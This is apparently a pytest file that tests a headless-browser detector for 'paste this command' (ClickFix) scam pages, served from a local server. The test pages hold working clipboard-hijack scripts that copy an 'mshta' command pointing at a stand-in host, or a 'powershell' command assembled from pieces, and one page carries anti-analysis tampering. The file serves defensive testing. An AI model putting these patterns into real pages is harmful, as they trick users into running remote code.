"""The "paste this command" check in a real browser, on pages served from this
machine. Skipped where Chromium isn't installed. No page is clicked, and the
commands in the pages are harmless placeholders."""

import asyncio
import json
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import pytest
from clickfix_samples import ORDINARY_SEEN, SCAMS_SEEN

from threadline import sandbox

PAGES = {name: html for name, kind, html in SCAMS_SEEN + ORDINARY_SEEN if kind == "page"}
STEPS = "<p>Verify you are human</p><p>Press Win + R</p><p>Press Ctrl + V</p><p>Press Enter</p>"
PAGES["copies on load"] = STEPS + "<script>navigator.clipboard.writeText('mshta https://x.example/SECRET')</script>"
PAGES["copies a selection"] = (
    "<p>Driver support. To repair the driver press Windows + R, then Ctrl + V and Enter.</p>"
    "<textarea id=t></textarea><script>t.value=['power','shell -c SECRET'].join('');t.select();"
    "document.title='copied '+document.execCommand('copy')</script>")
PAGES["inside a frame"] = "<h1>shop</h1><iframe srcdoc='" + STEPS + "'></iframe>"
PAGES["fights back"] = STEPS + (
    "<script>String.prototype.slice=()=>{throw 1};console.debug=()=>{};Object.defineProperty("
    "document,'body',{get(){throw 1}})</script>")
PAGES["plain shop"] = "<h1>Shoes</h1><p>Press Enter to search.</p>"


class _Server(BaseHTTPRequestHandler):
    def do_GET(self):
        body = PAGES[list(PAGES)[int(self.path.strip("/") or 0)]].encode()
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *args):
        pass


@pytest.fixture(scope="module")
def visits():
    """Every page's result, from one browser."""
    if not sandbox._PLAYWRIGHT_AVAILABLE:
        pytest.skip("playwright isn't installed here")
    server = ThreadingHTTPServer(("127.0.0.1", 0), _Server)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    patch = pytest.MonkeyPatch()
    patch.setattr(sandbox, "host_problem", lambda host: "")

    async def run():
        async with sandbox.async_playwright() as playwright:
            try:
                # localhost counts as a secure page, so the clipboard exists.
                browser = await playwright.chromium.launch()
            except sandbox.PlaywrightError:
                return None
            limit = asyncio.Semaphore(6)

            async def visit(number):
                async with limit:
                    return await sandbox.detonate(
                        f"http://localhost:{server.server_port}/{number}", 15000, browser=browser)

            results = await asyncio.gather(*map(visit, range(len(PAGES))))
            await browser.close()
            return dict(zip(PAGES, results))

    try:
        results = asyncio.run(run())
    finally:
        patch.undo()
        server.shutdown()
        server.server_close()
    if results is None:
        pytest.skip("Chromium isn't installed here")
    return results


def test_fake_checks_are_seen_and_not_taken_for_a_challenge(visits):
    for name, kind, _ in SCAMS_SEEN:
        if kind == "page":
            result = visits[name]
            assert (result["run_command"], result["bot_blocked"]) == ("likely", False), name
            assert result["threat_level"] == "malicious", name


def test_ordinary_pages_are_left_alone(visits):
    for name in [n for n, kind, _ in ORDINARY_SEEN if kind == "page"] + ["plain shop"]:
        assert visits[name]["run_command"] == "", name
    real = visits["real cloudflare"]
    assert real["bot_blocked"] and real["threat_level"] == "unverified"


def test_a_page_that_copies_by_itself_is_noticed_and_its_text_is_not_kept(visits):
    for name in ("copies on load", "copies a selection"):
        assert visits[name]["run_command"] == "likely", name
        assert "SECRET" not in json.dumps({k: v for k, v in visits[name].items() if k != "screenshot"})
    # The page is told the copy worked, as in any other browser.
    assert visits["copies a selection"]["title"] == "copied true"


def test_steps_in_a_frame_or_on_a_page_that_fights_back(visits):
    assert visits["inside a frame"]["run_command"] == "likely"
    assert visits["fights back"]["run_command"] == "likely"
